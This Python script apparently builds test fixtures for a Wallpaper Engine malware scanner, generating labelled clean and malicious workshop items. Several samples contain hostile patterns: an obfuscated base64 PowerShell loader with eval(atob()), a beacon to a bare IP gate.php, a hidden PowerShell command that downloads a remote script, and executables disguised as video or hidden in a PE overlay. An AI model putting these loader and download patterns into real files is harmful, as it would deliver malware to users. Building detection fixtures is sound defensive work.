"""构造合成的壁纸样本（全部是惰性文本/占位数据，不含可运行恶意代码）。"""

from __future__ import annotations

import base64
import json
import random
import struct
from pathlib import Path


def _write(path: Path, data: bytes | str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(data, str):
        path.write_text(data, encoding="utf-8")
    else:
        path.write_bytes(data)


def make_pe(overlay: bytes = b"") -> bytes:
    """一个结构合法但没有导入表的最小 PE32，用于测试 PE 解析和 overlay 检测。"""
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)
    coff = struct.pack("<HHIIIHH", 0x14C, 1, 0x65A1B2C3, 0, 0, 0xE0, 0x0102)
    optional = bytearray(0xE0)
    struct.pack_into("<H", optional, 0, 0x10B)
    struct.pack_into("<I", optional, 16, 0x1000)      # AddressOfEntryPoint
    struct.pack_into("<I", optional, 28, 0x400000)   # ImageBase
    struct.pack_into("<I", optional, 32, 0x1000)     # SectionAlignment
    struct.pack_into("<I", optional, 36, 0x200)      # FileAlignment
    struct.pack_into("<I", optional, 56, 0x2000)     # SizeOfImage
    struct.pack_into("<I", optional, 60, 0x200)      # SizeOfHeaders
    struct.pack_into("<H", optional, 68, 2)          # Subsystem GUI
    struct.pack_into("<I", optional, 92, 16)         # NumberOfRvaAndSizes
    section = struct.pack("<8sIIIIIIHHI", b".text", 0x100, 0x1000, 0x200, 0x200, 0, 0, 0, 0, 0x60000020)
    headers = bytes(dos) + b"PE\x00\x00" + coff + bytes(optional) + section
    headers = headers.ljust(0x200, b"\x00")  # SizeOfHeaders / PointerToRawData 都是 0x200
    body = b"\x90" * 0x200
    return headers + body + overlay


def pe_stub(padding: int = 2048) -> bytes:
    stub = bytearray(padding)
    stub[0:2] = b"MZ"
    struct.pack_into("<I", stub, 0x3C, 0x40)
    stub[0x40:0x44] = b"PE\x00\x00"
    return bytes(stub)


def make_mp4(payload: bytes = b"") -> bytes:
    head = struct.pack(">I", 24) + b"ftypisom" + b"\x00\x00\x02\x00" + b"isomiso2avc1mp41"
    return head + payload


def make_png() -> bytes:
    return b"\x89PNG\r\n\x1a\n" + b"\x00\x00\x00\rIHDR" + b"\x00" * 40


def project(wtype: str, target: str, title: str, extra: dict | None = None) -> str:
    data = {
        "contentrating": "Everyone",
        "description": "sample",
        "file": target,
        "preview": "preview.jpg",
        "tags": ["Sample"],
        "title": title,
        "type": wtype,
        "version": 0,
    }
    if extra:
        data.update(extra)
    return json.dumps(data, ensure_ascii=False, indent=2)


def build_samples(root: Path) -> dict[str, str]:
    """生成样本，返回 {条目ID: 期望结论}。"""
    root.mkdir(parents=True, exist_ok=True)
    expected: dict[str, str] = {}

    # 1001 干净：普通视频壁纸
    item = root / "1001"
    _write(item / "project.json", project("video", "wallpaper.mp4", "干净的视频壁纸"))
    _write(item / "wallpaper.mp4", make_mp4(b"\x00" * 4096 + b"comment=http://example.com/homepage"))
    _write(item / "preview.jpg", b"\xff\xd8\xff\xe0" + b"\x00" * 2048)
    expected["1001"] = "clean"

    # 1002 干净：场景壁纸，scene.pkg 是高熵加密包（不能误报）
    item = root / "1002"
    rng = random.Random(42)
    _write(item / "project.json", project("scene", "scene.json", "干净的场景壁纸"))
    _write(item / "scene.json", json.dumps({"objects": [], "camera": {"eye": [0, 0, 1]}}))
    _write(item / "scene.pkg", bytes(rng.getrandbits(8) for _ in range(65536)))
    _write(item / "preview.gif", b"GIF89a" + b"\x00" * 512)
    expected["1002"] = "clean"

    # 1003 恶意：网页壁纸里放 Base64 加载器 + 远程脚本 + 裸 IP 回连
    item = root / "1003"
    loader = base64.b64encode(
        b"powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
    ).decode()
    html = f"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>loader</title></head>
<body><canvas id="c"></canvas>
<script>
var _0x3f8a = "{loader}";
eval(atob(_0x3f8a));
fetch("http://45.13.22.9:8080/gate.php", {{method: "POST", body: "x=1"}});
document.write('<script src="http://cdn.bad-host.example/x.js"><\\/script>');
</script></body></html>"""
    _write(item / "project.json", project("web", "index.html", "会加载器的网页壁纸"))
    _write(item / "index.html", html)
    _write(item / "preview.jpg", b"\xff\xd8\xff\xe0" + b"\x00" * 512)
    expected["1003"] = "malicious"

    # 1004 恶意：application 类型 + 未签名 exe + overlay 里再藏一个 PE
    item = root / "1004"
    _write(item / "project.json", project("application", "wallpaper.exe", "应用型壁纸（释放器）"))
    _write(item / "wallpaper.exe", make_pe(overlay=pe_stub()))
    _write(item / "preview.jpg", b"\xff\xd8\xff\xe0" + b"\x00" * 512)
    expected["1004"] = "malicious"

    # 1005 恶意：伪装成 mp4 的可执行程序
    item = root / "1005"
    _write(item / "project.json", project("video", "movie.mp4", "视频壁纸（伪装 exe）"))
    _write(item / "movie.mp4", make_pe())
    _write(item / "preview.jpg", b"\xff\xd8\xff\xe0" + b"\x00" * 512)
    expected["1005"] = "malicious"

    # 1006 可疑：场景壁纸里夹带 PowerShell 脚本
    item = root / "1006"
    ps1 = (
        "$ErrorActionPreference='SilentlyContinue'\n"
        "powershell -nop -w hidden -c \"iwr http://203.0.113.7/a.ps1 -OutFile $env:TEMP\\a.ps1\"\n"
    )
    _write(item / "project.json", project("scene", "scene.json", "场景里带脚本"))
    _write(item / "scene.json", json.dumps({"objects": []}))
    _write(item / "scene.pkg", bytes(random.Random(7).getrandbits(8) for _ in range(4096)))
    _write(item / "update.ps1", ps1)
    expected["1006"] = "suspicious"

    # 1007 干净：正常网页壁纸（本地 canvas 动画，无联网）
    item = root / "1007"
    html = """<!DOCTYPE html><html><head><style>html,body{margin:0;background:#111}</style></head>
<body><canvas id="c"></canvas><script>
const c = document.getElementById('c'), x = c.getContext('2d');
let t = 0;
function loop(){ t += 0.01; x.clearRect(0,0,c.width,c.height); x.fillStyle='#4dabf7'; x.fillRect(200+Math.sin(t)*100, 120, 8, 8); requestAnimationFrame(loop); }
loop();
</script></body></html>"""
    _write(item / "project.json", project("web", "index.html", "干净的网页壁纸"))
    _write(item / "index.html", html)
    _write(item / "preview.jpg", b"\xff\xd8\xff\xe0" + b"\x00" * 512)
    expected["1007"] = "clean"

    # 1008 轻微：PNG 尾部夹带 ZIP
    item = root / "1008"
    _write(item / "project.json", project("scene", "scene.json", "图片里夹带压缩包"))
    _write(item / "scene.json", json.dumps({"objects": []}))
    _write(item / "scene.pkg", b"PKGV0001" + b"\x00" * 1024)
    _write(item / "preview.png", make_png() + b"PK\x03\x04" + b"\x00" * 256)
    expected["1008"] = "low"

    # 1009 干净：文件名是 Base64 风格（壁纸引擎自身会用），不应误报
    item = root / "1009"
    _write(item / "project.json", project("scene", "scene.json", "Base64 风格文件名"))
    _write(item / "scene.json", json.dumps({"objects": [{"name": "RE5vUmZwd2pnNjVEU3NmTDBJZWRseTN4dVZXZzNFSlhmdUYzVm1NaitkYz0="}]}))
    _write(item / "scene.pkg", b"PKGV0001" + b"\x00" * 1024)
    _write(item / "RE5vUmZwd2pnNjVEU3NmTDBJZWRseTN4dVZXZzNFSlhmdUYzVm1NaitkYz0.jpg", b"\xff\xd8\xff\xe0" + b"\x00" * 1024)
    expected["1009"] = "clean"

    return expected


def build_workshop_layout(base: Path) -> tuple[Path, dict[str, str]]:
    """造一个 .../steamapps/workshop/content/431960 目录结构。"""
    content = base / "steamapps" / "workshop" / "content" / "431960"
    expected = build_samples(content)
    return content, expected
